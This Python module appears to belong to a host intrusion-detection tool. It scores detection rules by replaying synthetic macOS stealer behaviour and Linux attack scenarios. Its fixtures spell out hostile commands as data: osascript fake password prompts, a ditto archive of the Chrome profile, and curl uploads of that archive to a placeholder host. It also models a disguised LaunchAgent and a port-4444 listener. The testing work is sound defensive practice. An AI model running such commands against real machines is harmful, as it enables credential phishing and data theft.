"""Replays: known-bad and known-harmless behavior, and whether each rule fired.

macOS replays are synthetic. They take a real snapshot of the Mac and add
records to a copy of it (a new LaunchAgent, a stealer-like process), so
nothing on the Mac changes. Linux replays are real: linux/lab.sh runs them in
a disposable VM and records the audit log.
"""

from __future__ import annotations

import copy
import json
from dataclasses import dataclass, field
from pathlib import Path

from . import audit, detect

HOME = str(Path.home())


@dataclass
class Result:
    name: str
    kind: str  # attack or benign
    expected: set[str]
    fired: set[str] = field(default_factory=set)

    @property
    def caught(self) -> bool:
        return self.expected <= self.fired

    @property
    def missed(self) -> set[str]:
        return self.expected - self.fired

    @property
    def extra(self) -> set[str]:
        return self.fired - self.expected


def _with(snap: dict, section: str, record: dict) -> dict:
    s = copy.deepcopy(snap)
    s.setdefault(section, []).append(record)
    return s


def mac_replays(base: dict) -> list[tuple[str, str, set[str], dict]]:
    """(name, kind, expected rules, mutated snapshot). Built from the real
    baseline so every other record stays exactly as it was."""
    hidden = f"{HOME}/Library/Application Support/.helper/helper"
    out = []
    out.append(("stealer-launch-agent", "attack", {"M1", "M2", "M3"}, _with(base, "launch_items", {
        "file": f"{HOME}/Library/LaunchAgents/com.apple.updater.plist", "scope": "user", "sha256": "f" * 64,
        "label": "com.apple.updater", "program": hidden, "args": [hidden], "run_at_load": True, "keep_alive": True,
        "signature": {"status": "adhoc"}})))
    out.append(("process-from-hidden-folder", "attack", {"M4"}, _with(base, "processes", {
        "pid": 99901, "ppid": 1, "user": "me", "exe": hidden, "args": hidden})))
    out.append(("fake-password-dialog", "attack", {"M5"}, _with(base, "processes", {
        "pid": 99902, "ppid": 1, "user": "me", "exe": "/usr/bin/osascript",
        "args": 'osascript -e display dialog "macOS needs your password to update" default answer "" with hidden answer'})))
    out.append(("fake-password-dialog-jxa", "attack", {"M5"}, _with(base, "processes", {
        "pid": 99906, "ppid": 1, "user": "me", "exe": "/usr/bin/osascript",
        "args": "osascript -l JavaScript -e var app = Application.currentApplication(); app.includeStandardAdditions = true; "
                "app.displayDialog('Enter your password to continue', {defaultAnswer: '', hiddenAnswer: true})"})))
    out.append(("upload-from-user-tmpdir", "attack", {"M7"}, _with(base, "processes", {
        "pid": 99907, "ppid": 1, "user": "me", "exe": "/usr/bin/curl",
        "args": "curl --data-binary @/var/folders/7x/abc123/T/out.zip https://example.invalid/u"})))
    out.append(("stage-browser-data", "attack", {"M6"}, _with(base, "processes", {
        "pid": 99903, "ppid": 1, "user": "me", "exe": "/usr/bin/ditto",
        "args": f"ditto -c -k --sequesterRsrc --keepParent {HOME}/Library/Application Support/Google/Chrome /tmp/out.zip"})))
    out.append(("upload-archive", "attack", {"M7"}, _with(base, "processes", {
        "pid": 99904, "ppid": 1, "user": "me", "exe": "/usr/bin/curl",
        "args": "curl -X POST -F file=@/tmp/out.zip https://example.invalid/upload"})))
    out.append(("new-listener", "attack", {"M8"}, _with(base, "sockets", {
        "pid": 99905, "command": "helper", "name": "*:4444", "local": "*:4444", "remote": None, "state": "LISTEN"})))
    zs = copy.deepcopy(base)
    zfile = f"{HOME}/.zshrc"
    found = [f for f in zs.setdefault("shell_files", []) if f["file"] == zfile]
    if found:
        found[0]["sha256"] = "0" * 64
        found[0]["risky_lines"] = sorted(set(found[0].get("risky_lines", [])) | {"download piped into a shell"})
    else:
        zs["shell_files"].append({"file": zfile, "sha256": "0" * 64, "risky_lines": ["download piped into a shell"]})
    out.append(("shell-file-download-and-run", "attack", {"M9", "M10"} if found else {"M10"}, zs))
    out.append(("same-machine-again", "benign", set(), copy.deepcopy(base)))
    return out


def score_mac(base: dict, later: list[dict] | None = None) -> list[Result]:
    results = []
    for name, kind, expected, snap in mac_replays(base):
        fired = {a.rule for a in detect.detect(base, snap)}
        results.append(Result(name, kind, expected, fired))
    for i, snap in enumerate(later or [], 1):
        fired = {a.rule for a in detect.detect(base, snap)}
        results.append(Result(f"real-snapshot-{i}", "benign", set(), fired))
    return results


LINUX_EXPECT = {
    "script-reads-cloud-creds": {"L1"},
    "tmp-binary-reads-ssh-key": {"L1", "L2"},
    "browser-db-copied-to-tmp": {"L1"},
    "exec-from-dev-shm": {"L2"},
    "systemd-user-persistence": {"L3"},
    "bashrc-download-and-run": {"L3"},
    "renamed-reader-evasion": {"L1"},
    "ssh-keygen-fingerprint": set(),
    "git-status": set(),
    "write-notes-file": set(),
}


def score_linux(out_dir: Path) -> tuple[list[Result], int]:
    replays = json.loads((out_dir / "replays.json").read_text())
    events = audit.parse((out_dir / "audit.log").read_text(errors="replace"))
    results = []
    for r in replays:
        evs = [e for e in events if r["start"] <= e.time <= r["end"]]
        fired = {a.rule for a in audit.detect(evs)}
        results.append(Result(r["name"], r["kind"], LINUX_EXPECT.get(r["name"], set()), fired))
    return results, len(events)


def table(results: list[Result]) -> str:
    lines = ["| Replay | Kind | Expected | Fired | Result |", "|---|---|---|---|---|"]
    for r in results:
        if r.kind == "attack":
            verdict = "caught" if r.caught else f"MISSED {', '.join(sorted(r.missed))}"
        else:
            verdict = "quiet" if not r.fired else f"FALSE ALARM {', '.join(sorted(r.fired))}"
        if r.kind == "attack" and r.extra:
            verdict += f" (also {', '.join(sorted(r.extra))})"
        lines.append(f"| `{r.name}` | {r.kind} | {', '.join(sorted(r.expected)) or 'none'} | "
                     f"{', '.join(sorted(r.fired)) or 'none'} | {verdict} |")
    return "\n".join(lines)


def totals(results: list[Result]) -> dict:
    attacks = [r for r in results if r.kind == "attack"]
    benign = [r for r in results if r.kind == "benign"]
    return {
        "attacks": len(attacks),
        "caught": sum(r.caught for r in attacks),
        "benign": len(benign),
        "false_alarms": sum(bool(r.fired) for r in benign),
    }
